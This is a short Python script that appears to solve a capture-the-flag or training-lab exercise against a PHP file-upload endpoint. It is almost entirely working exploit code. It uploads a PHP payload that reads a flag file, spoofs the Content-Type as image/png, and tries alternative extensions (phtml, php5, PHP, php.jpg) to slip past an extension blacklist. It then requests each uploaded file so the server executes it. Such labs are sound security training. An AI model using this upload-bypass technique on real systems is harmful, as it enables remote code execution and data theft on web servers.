"""19 File upload: bypass an extension blacklist and a client-trusted Content-Type check."""
import requests
from common import PHP, step, show, find_flag, done

URL = f"{PHP}/upload.php"
SHELL = b"<?php echo file_get_contents(__DIR__ . '/../upload_flag.txt'); ?>"


def up(name, ctype, data=SHELL):
    r = requests.post(URL, files={"avatar": (name, data, ctype)})
    return r.status_code, r.text.strip()


step("Map the filters one variable at a time")
show("shell.php  image/png", up("shell.php", "image/png"))
show("shell.txt  text/plain", up("shell.txt", "text/plain"))
show("shell.txt  image/png", up("shell.txt", "image/png"))
step("Extension blacklist + client-supplied MIME. Try alternative PHP extensions")
flag = None
for ext in ["phtml", "php5", "PHP", "php.jpg"]:
    code, body = up(f"shell.{ext}", "image/png")
    r = requests.get(f"{PHP}/uploads/shell.{ext}")
    print(f"    .{ext:8} upload={code}  fetch={r.status_code}  body={r.text.strip()[:60]!r}")
    if find_flag(r.text):
        flag = find_flag(r.text)
        break
done(flag)
